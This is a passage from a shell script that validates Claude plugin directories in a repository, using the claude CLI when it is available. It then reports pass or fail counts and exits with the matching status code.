    echo "validate: SKIPPED (MAXINE_AGENTS_SKIP_CLI_VALIDATE=1)"
elif command -v claude >/dev/null 2>&1; then
    for plugin in "$repo_root"/plugins/*/; do
        [ -f "$plugin/.claude-plugin/plugin.json" ] || continue
        name=$(basename "$plugin")
        profile=0
        [ "$name" = maxine-agents ] && profile=1
        validate_with claude "$plugin" "$name" "$profile"
    done
else
    echo "validate: SKIPPED (claude CLI not on PATH; frontmatter lint still ran)"
fi

if [ "$comp_count" -eq 0 ]; then
    echo "check-plugin-validate: no components found yet, ok"
    exit 0
fi
if [ "$fail" -eq 0 ]; then
    echo "check-plugin-validate: ok"
    exit 0
fi
echo "check-plugin-validate: $fail problem(s) FAILED" >&2
exit 1
